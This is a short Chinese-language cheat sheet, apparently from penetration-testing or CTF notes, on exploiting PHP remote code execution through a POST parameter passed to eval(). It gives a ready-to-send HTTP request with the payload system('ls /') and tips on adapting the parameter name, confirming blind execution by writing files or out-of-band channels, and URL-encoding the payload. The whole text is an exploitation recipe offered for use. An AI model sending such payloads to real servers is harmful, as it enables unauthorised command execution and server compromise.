# POST 文件上传 / 表单参数执行

## 适用场景

上传/表单接口的 POST 参数被服务端当作代码执行，例如：

```php
eval($_POST['data']);
```

## 请求示例

```http
POST /upload.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

data=system('ls /');
```

- 请求体为 `参数名=参数值` 形式：`data` 是服务端接收的参数名，需按实际接口替换。
- 参数值 `system('ls /')` 是 PHP 代码，执行后回显服务器根目录。
- 若页面无回显，可改用写文件或带外方式验证执行结果。
- 发送前注意 URL 编码，避免 `&`、`=`、引号等字符被当作分隔符解析。
